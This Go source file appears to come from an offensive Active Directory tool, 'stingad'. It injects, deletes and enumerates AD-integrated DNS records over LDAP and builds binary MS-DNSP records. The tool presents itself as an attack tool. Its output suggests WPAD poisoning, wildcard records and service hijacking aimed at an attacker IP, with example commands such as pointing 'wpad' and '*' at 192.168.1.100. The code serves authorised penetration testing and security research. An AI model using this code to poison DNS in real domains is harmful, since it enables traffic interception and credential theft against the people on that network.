package ldap

import (
	"encoding/binary"
	"fmt"
	"net"
	"strings"
	"time"

	"github.com/go-ldap/ldap/v3"
	"github.com/stingrai-io/stingad/internal/auth"
	"github.com/stingrai-io/stingad/internal/output"
)

// DNSRecord represents a DNS record in ADIDNS
type DNSRecord struct {
	Name      string
	Type      string
	Data      string
	TTL       uint32
	Timestamp time.Time
}

// DNSZone represents an ADIDNS zone
type DNSZone struct {
	Name      string
	DN        string
	Partition string
}

// AddDNSRecord adds a DNS record to ADIDNS via LDAP
func AddDNSRecord(name, recordType, data string, ttl uint32) error {
	output.PrintHeader("Add ADIDNS Record")
	output.PrintInfo("Record Name: %s", name)
	output.PrintInfo("Type: %s", recordType)
	output.PrintInfo("Data: %s", data)

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("not connected to domain")
	}

	// Ensure LDAP connection
	if ctx.Conn == nil {
		if err := ctx.Connect(); err != nil {
			return fmt.Errorf("failed to connect to LDAP: %w", err)
		}
	}

	// Determine zone (use domain name by default)
	zone := ctx.Domain
	output.PrintVerbose("DNS Zone: %s", zone)

	// Build DN for DNS node
	dn := buildDNSNodeDN(name, zone, ctx.BaseDN)
	output.PrintVerbose("DN: %s", dn)

	// Check if record already exists
	exists, err := checkDNSNodeExists(ctx, dn)
	if err != nil {
		return fmt.Errorf("failed to check if record exists: %w", err)
	}

	if exists {
		return fmt.Errorf("DNS record already exists: %s", name)
	}

	// Build DNS record data
	dnsRecordData, err := buildDNSRecordData(recordType, data, ttl)
	if err != nil {
		return fmt.Errorf("failed to build DNS record: %w", err)
	}

	output.PrintVerbose("DNS record data size: %d bytes", len(dnsRecordData))

	// Create LDAP add request
	addReq := ldap.NewAddRequest(dn, nil)
	// A dnsNode's attributes are objectClass, its naming attribute "dc" (the
	// record label), and the binary "dnsRecord". The old code set "dNSHostName"
	// — which belongs to computer objects, not dnsNode — causing LDAP 65
	// "Object Class Violation".
	addReq.Attribute("objectClass", []string{"dnsNode"})
	addReq.Attribute("dc", []string{name})
	addReq.Attribute("dnsRecord", []string{string(dnsRecordData)})

	// Add the DNS node
	if err := ctx.Conn.Add(addReq); err != nil {
		return fmt.Errorf("failed to add DNS record: %w", err)
	}

	output.PrintSuccess("✓ DNS record added successfully!")
	output.PrintInfo("Record: %s.%s -> %s", name, zone, data)
	output.Print("")
	output.PrintWarning("Attack Usage:")
	output.PrintInfo("  • WPAD poisoning: add-dns --name wpad --ip <attacker-ip>")
	output.PrintInfo("  • Wildcard capture: add-dns --name * --ip <attacker-ip>")
	output.PrintInfo("  • Service hijacking: add-dns --name <service> --ip <attacker-ip>")

	return nil
}

// RemoveDNSRecord removes a DNS record from ADIDNS
func RemoveDNSRecord(name string) error {
	output.PrintHeader("Remove ADIDNS Record")
	output.PrintInfo("Record Name: %s", name)

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("not connected to domain")
	}

	// Ensure LDAP connection
	if ctx.Conn == nil {
		if err := ctx.Connect(); err != nil {
			return fmt.Errorf("failed to connect to LDAP: %w", err)
		}
	}

	// Determine zone
	zone := ctx.Domain

	// Build DN
	dn := buildDNSNodeDN(name, zone, ctx.BaseDN)
	output.PrintVerbose("DN: %s", dn)

	// Check if record exists
	exists, err := checkDNSNodeExists(ctx, dn)
	if err != nil {
		return fmt.Errorf("failed to check if record exists: %w", err)
	}

	if !exists {
		return fmt.Errorf("DNS record does not exist: %s", name)
	}

	// Delete the DNS node
	delReq := ldap.NewDelRequest(dn, nil)
	if err := ctx.Conn.Del(delReq); err != nil {
		return fmt.Errorf("failed to remove DNS record: %w", err)
	}

	output.PrintSuccess("✓ DNS record removed successfully!")
	output.PrintInfo("Record: %s.%s", name, zone)

	return nil
}

// ListDNSZones lists all ADIDNS zones in the domain
func ListDNSZones() error {
	output.PrintHeader("ADIDNS Zones")
	output.PrintInfo("Enumerating Active Directory-Integrated DNS zones...")
	output.Print("")

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("not connected to domain")
	}

	// Ensure LDAP connection
	if ctx.Conn == nil {
		if err := ctx.Connect(); err != nil {
			return fmt.Errorf("failed to connect to LDAP: %w", err)
		}
	}

	// Search for DNS zones in DomainDNSZones
	zones := []DNSZone{}

	// Check DomainDNSZones partition
	baseDN := fmt.Sprintf("CN=MicrosoftDNS,DC=DomainDNSZones,%s", ctx.BaseDN)
	domainZones, err := searchDNSZones(ctx, baseDN, "DomainDNSZones")
	if err != nil {
		output.PrintVerbose("No DomainDNSZones found: %v", err)
	} else {
		zones = append(zones, domainZones...)
	}

	// Check ForestDNSZones partition
	baseDN = fmt.Sprintf("CN=MicrosoftDNS,DC=ForestDNSZones,%s", ctx.BaseDN)
	forestZones, err := searchDNSZones(ctx, baseDN, "ForestDNSZones")
	if err != nil {
		output.PrintVerbose("No ForestDNSZones found: %v", err)
	} else {
		zones = append(zones, forestZones...)
	}

	if len(zones) == 0 {
		output.PrintWarning("No ADIDNS zones found")
		return nil
	}

	// Display zones
	output.PrintSuccess("Found %d ADIDNS zone(s):", len(zones))
	output.Print("")

	for i, zone := range zones {
		output.PrintInfo("[%d] %s", i+1, zone.Name)
		output.PrintVerbose("    Partition: %s", zone.Partition)
		output.PrintVerbose("    DN: %s", zone.DN)

		// Count records in zone
		recordCount, err := countDNSRecords(ctx, zone.DN)
		if err == nil {
			output.PrintInfo("    Records: %d", recordCount)
		}
		output.Print("")
	}

	output.PrintWarning("Attack Opportunities:")
	output.PrintInfo("  • Add malicious DNS records to hijack traffic")
	output.PrintInfo("  • Create wildcard records for credential capture")
	output.PrintInfo("  • Poison WPAD for proxy credential theft")
	output.Print("")
	output.PrintInfo("Commands:")
	output.PrintInfo("  stingad add-dns --name wpad --ip 192.168.1.100")
	output.PrintInfo("  stingad add-dns --name * --ip 192.168.1.100")
	output.PrintInfo("  stingad list-dns-records --zone %s", zones[0].Name)

	return nil
}

// ListDNSRecords lists DNS records in a specific zone
func ListDNSRecords(zoneName string) error {
	output.PrintHeader("ADIDNS Records")
	output.PrintInfo("Zone: %s", zoneName)
	output.Print("")

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("not connected to domain")
	}

	// Ensure LDAP connection
	if ctx.Conn == nil {
		if err := ctx.Connect(); err != nil {
			return fmt.Errorf("failed to connect to LDAP: %w", err)
		}
	}

	// If no zone specified, use domain
	if zoneName == "" {
		zoneName = ctx.Domain
	}

	// Build zone DN
	zoneDN := fmt.Sprintf("DC=%s,CN=MicrosoftDNS,DC=DomainDNSZones,%s", zoneName, ctx.BaseDN)

	// Search for DNS nodes
	filter := "(objectClass=dnsNode)"
	attributes := []string{"dc", "dNSHostName", "dnsRecord", "dNSTombstoned"}

	searchReq := ldap.NewSearchRequest(
		zoneDN,
		ldap.ScopeWholeSubtree,
		ldap.NeverDerefAliases,
		0, 0, false,
		filter,
		attributes,
		nil,
	)

	result, err := ctx.Conn.Search(searchReq)
	if err != nil {
		return fmt.Errorf("failed to search DNS records: %w", err)
	}

	if len(result.Entries) == 0 {
		output.PrintWarning("No DNS records found in zone")
		return nil
	}

	output.PrintSuccess("Found %d DNS record(s):", len(result.Entries))
	output.Print("")

	for i, entry := range result.Entries {
		name := entry.GetAttributeValue("dc")
		if name == "" {
			name = entry.GetAttributeValue("dNSHostName")
		}
		if name == "" {
			name = "(root)"
		}

		tombstoned := entry.GetAttributeValue("dNSTombstoned")
		if tombstoned == "TRUE" {
			output.PrintVerbose("[%d] %s (TOMBSTONED)", i+1, name)
			continue
		}

		output.PrintInfo("[%d] %s", i+1, name)

		// Parse DNS record data
		dnsRecordBytes := entry.GetRawAttributeValue("dnsRecord")
		if len(dnsRecordBytes) > 0 {
			record, err := parseDNSRecordData(dnsRecordBytes)
			if err == nil {
				output.PrintInfo("    Type: %s", record.Type)
				output.PrintInfo("    Data: %s", record.Data)
				output.PrintVerbose("    TTL: %d seconds", record.TTL)
			}
		}

		if i < len(result.Entries)-1 {
			output.Print("")
		}
	}

	return nil
}

// Helper functions

// buildDNSNodeDN builds the DN for a DNS node
func buildDNSNodeDN(name, zone, baseDN string) string {
	// Clean up name
	name = strings.TrimSuffix(name, ".")
	name = strings.TrimSuffix(name, "."+zone)

	// Build DN: DC=name,DC=zone,CN=MicrosoftDNS,DC=DomainDNSZones,DC=...
	return fmt.Sprintf("DC=%s,DC=%s,CN=MicrosoftDNS,DC=DomainDNSZones,%s", name, zone, baseDN)
}

// checkDNSNodeExists checks if a DNS node exists
func checkDNSNodeExists(ctx *auth.Context, dn string) (bool, error) {
	searchReq := ldap.NewSearchRequest(
		dn,
		ldap.ScopeBaseObject,
		ldap.NeverDerefAliases,
		0, 0, false,
		"(objectClass=*)",
		[]string{"dn"},
		nil,
	)

	_, err := ctx.Conn.Search(searchReq)
	if err != nil {
		if ldap.IsErrorWithCode(err, ldap.LDAPResultNoSuchObject) {
			return false, nil
		}
		return false, err
	}

	return true, nil
}

// buildDNSRecordData builds the binary DNS record data (MS-DNSP format)
func buildDNSRecordData(recordType, data string, ttl uint32) ([]byte, error) {
	switch strings.ToUpper(recordType) {
	case "A":
		return buildARecord(data, ttl)
	case "AAAA":
		return buildAAAARecord(data, ttl)
	case "CNAME":
		return buildCNAMERecord(data, ttl)
	default:
		return nil, fmt.Errorf("unsupported record type: %s", recordType)
	}
}

// buildARecord builds an A record (IPv4)
func buildARecord(ipStr string, ttl uint32) ([]byte, error) {
	// Parse IP address
	ip := net.ParseIP(ipStr)
	if ip == nil {
		return nil, fmt.Errorf("invalid IP address: %s", ipStr)
	}

	ip = ip.To4()
	if ip == nil {
		return nil, fmt.Errorf("not an IPv4 address: %s", ipStr)
	}

	// DNS Record structure (MS-DNSP 2.3.2.2)
	// Total size: 24 bytes + data
	record := make([]byte, 24)

	// Data length (2 bytes) - for A record, data is 4 bytes (IPv4)
	binary.LittleEndian.PutUint16(record[0:2], 4)

	// Data type (2 bytes) - 1 = A record
	binary.LittleEndian.PutUint16(record[2:4], 1)

	// Version (1 byte) - 5
	record[4] = 5

	// Rank (1 byte) - 240 (RANK_ZONE)
	record[5] = 240

	// Flags (2 bytes) - 0
	binary.LittleEndian.PutUint16(record[6:8], 0)

	// Serial (4 bytes) - current timestamp
	serial := uint32(time.Now().Unix())
	binary.LittleEndian.PutUint32(record[8:12], serial)

	// TTL (4 bytes)
	if ttl == 0 {
		ttl = 600 // Default 10 minutes
	}
	binary.LittleEndian.PutUint32(record[12:16], ttl)

	// Reserved (4 bytes) - 0
	binary.LittleEndian.PutUint32(record[16:20], 0)

	// Timestamp (4 bytes) - 0 for static records
	binary.LittleEndian.PutUint32(record[20:24], 0)

	// Append IP address (4 bytes)
	record = append(record, ip...)

	return record, nil
}

// buildAAAARecord builds an AAAA record (IPv6)
func buildAAAARecord(ipStr string, ttl uint32) ([]byte, error) {
	// Parse IP address
	ip := net.ParseIP(ipStr)
	if ip == nil {
		return nil, fmt.Errorf("invalid IP address: %s", ipStr)
	}

	ip = ip.To16()
	if ip == nil {
		return nil, fmt.Errorf("not an IPv6 address: %s", ipStr)
	}

	// DNS Record structure
	record := make([]byte, 24)

	// Data length - IPv6 is 16 bytes
	binary.LittleEndian.PutUint16(record[0:2], 16)

	// Data type - 28 = AAAA record
	binary.LittleEndian.PutUint16(record[2:4], 28)

	// Version
	record[4] = 5

	// Rank
	record[5] = 240

	// Flags
	binary.LittleEndian.PutUint16(record[6:8], 0)

	// Serial
	serial := uint32(time.Now().Unix())
	binary.LittleEndian.PutUint32(record[8:12], serial)

	// TTL
	if ttl == 0 {
		ttl = 600
	}
	binary.LittleEndian.PutUint32(record[12:16], ttl)

	// Reserved
	binary.LittleEndian.PutUint32(record[16:20], 0)

	// Timestamp
	binary.LittleEndian.PutUint32(record[20:24], 0)

	// Append IP address (16 bytes)
	record = append(record, ip...)

	return record, nil
}

// buildCNAMERecord builds a CNAME record
func buildCNAMERecord(target string, ttl uint32) ([]byte, error) {
	// Encode target as DNS name (length-prefixed labels)
	targetBytes := encodeDNSName(target)

	// DNS Record structure
	record := make([]byte, 24)

	// Data length
	binary.LittleEndian.PutUint16(record[0:2], uint16(len(targetBytes)))

	// Data type - 5 = CNAME record
	binary.LittleEndian.PutUint16(record[2:4], 5)

	// Version
	record[4] = 5

	// Rank
	record[5] = 240

	// Flags
	binary.LittleEndian.PutUint16(record[6:8], 0)

	// Serial
	serial := uint32(time.Now().Unix())
	binary.LittleEndian.PutUint32(record[8:12], serial)

	// TTL
	if ttl == 0 {
		ttl = 600
	}
	binary.LittleEndian.PutUint32(record[12:16], ttl)

	// Reserved
	binary.LittleEndian.PutUint32(record[16:20], 0)

	// Timestamp
	binary.LittleEndian.PutUint32(record[20:24], 0)

	// Append target name
	record = append(record, targetBytes...)

	return record, nil
}

// encodeDNSName encodes a DNS name as length-prefixed labels
func encodeDNSName(name string) []byte {
	labels := strings.Split(name, ".")
	var encoded []byte

	for _, label := range labels {
		if label == "" {
			continue
		}
		encoded = append(encoded, byte(len(label)))
		encoded = append(encoded, []byte(label)...)
	}

	// Null terminator
	encoded = append(encoded, 0)

	return encoded
}

// parseDNSRecordData parses binary DNS record data
func parseDNSRecordData(data []byte) (*DNSRecord, error) {
	if len(data) < 24 {
		return nil, fmt.Errorf("DNS record too short")
	}

	record := &DNSRecord{}

	// Parse header
	dataLen := binary.LittleEndian.Uint16(data[0:2])
	dataType := binary.LittleEndian.Uint16(data[2:4])
	record.TTL = binary.LittleEndian.Uint32(data[12:16])

	// Parse based on type
	recordData := data[24:]
	if len(recordData) < int(dataLen) {
		return nil, fmt.Errorf("incomplete DNS record data")
	}

	switch dataType {
	case 1: // A record
		record.Type = "A"
		if len(recordData) >= 4 {
			ip := net.IPv4(recordData[0], recordData[1], recordData[2], recordData[3])
			record.Data = ip.String()
		}
	case 28: // AAAA record
		record.Type = "AAAA"
		if len(recordData) >= 16 {
			ip := net.IP(recordData[0:16])
			record.Data = ip.String()
		}
	case 5: // CNAME record
		record.Type = "CNAME"
		record.Data = decodeDNSName(recordData)
	default:
		record.Type = fmt.Sprintf("TYPE%d", dataType)
		record.Data = fmt.Sprintf("%x", recordData[:dataLen])
	}

	return record, nil
}

// decodeDNSName decodes a length-prefixed DNS name
func decodeDNSName(data []byte) string {
	var labels []string
	i := 0

	for i < len(data) {
		length := int(data[i])
		if length == 0 {
			break
		}
		i++
		if i+length > len(data) {
			break
		}
		labels = append(labels, string(data[i:i+length]))
		i += length
	}

	return strings.Join(labels, ".")
}

// searchDNSZones searches for DNS zones in a partition
func searchDNSZones(ctx *auth.Context, baseDN, partition string) ([]DNSZone, error) {
	filter := "(objectClass=dnsZone)"
	attributes := []string{"dc", "distinguishedName"}

	searchReq := ldap.NewSearchRequest(
		baseDN,
		ldap.ScopeSingleLevel,
		ldap.NeverDerefAliases,
		0, 0, false,
		filter,
		attributes,
		nil,
	)

	result, err := ctx.Conn.Search(searchReq)
	if err != nil {
		return nil, err
	}

	var zones []DNSZone
	for _, entry := range result.Entries {
		zone := DNSZone{
			Name:      entry.GetAttributeValue("dc"),
			DN:        entry.DN,
			Partition: partition,
		}
		zones = append(zones, zone)
	}

	return zones, nil
}

// countDNSRecords counts DNS records in a zone
func countDNSRecords(ctx *auth.Context, zoneDN string) (int, error) {
	filter := "(&(objectClass=dnsNode)(!(dNSTombstoned=TRUE)))"

	searchReq := ldap.NewSearchRequest(
		zoneDN,
		ldap.ScopeWholeSubtree,
		ldap.NeverDerefAliases,
		0, 0, false,
		filter,
		[]string{"dn"},
		nil,
	)

	result, err := ctx.Conn.Search(searchReq)
	if err != nil {
		return 0, err
	}

	return len(result.Entries), nil
}
